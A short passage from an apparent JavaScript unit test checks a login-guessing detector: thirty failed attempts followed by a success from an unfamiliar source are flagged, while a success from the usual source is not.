	const many = Array.from({ length: 30 }, (_, i) => ({ time: i * 1000, user: 'anna', from: `x${i}`, worked: false }));
	expect(guessed([won(0, 'home'), ...many, won(40_000, 'home')])).toEqual([]);
	expect(guessed([won(0, 'home'), ...many, won(40_000, 'new')])).toMatchObject([{ from: 'new', failures: 30 }]);
});
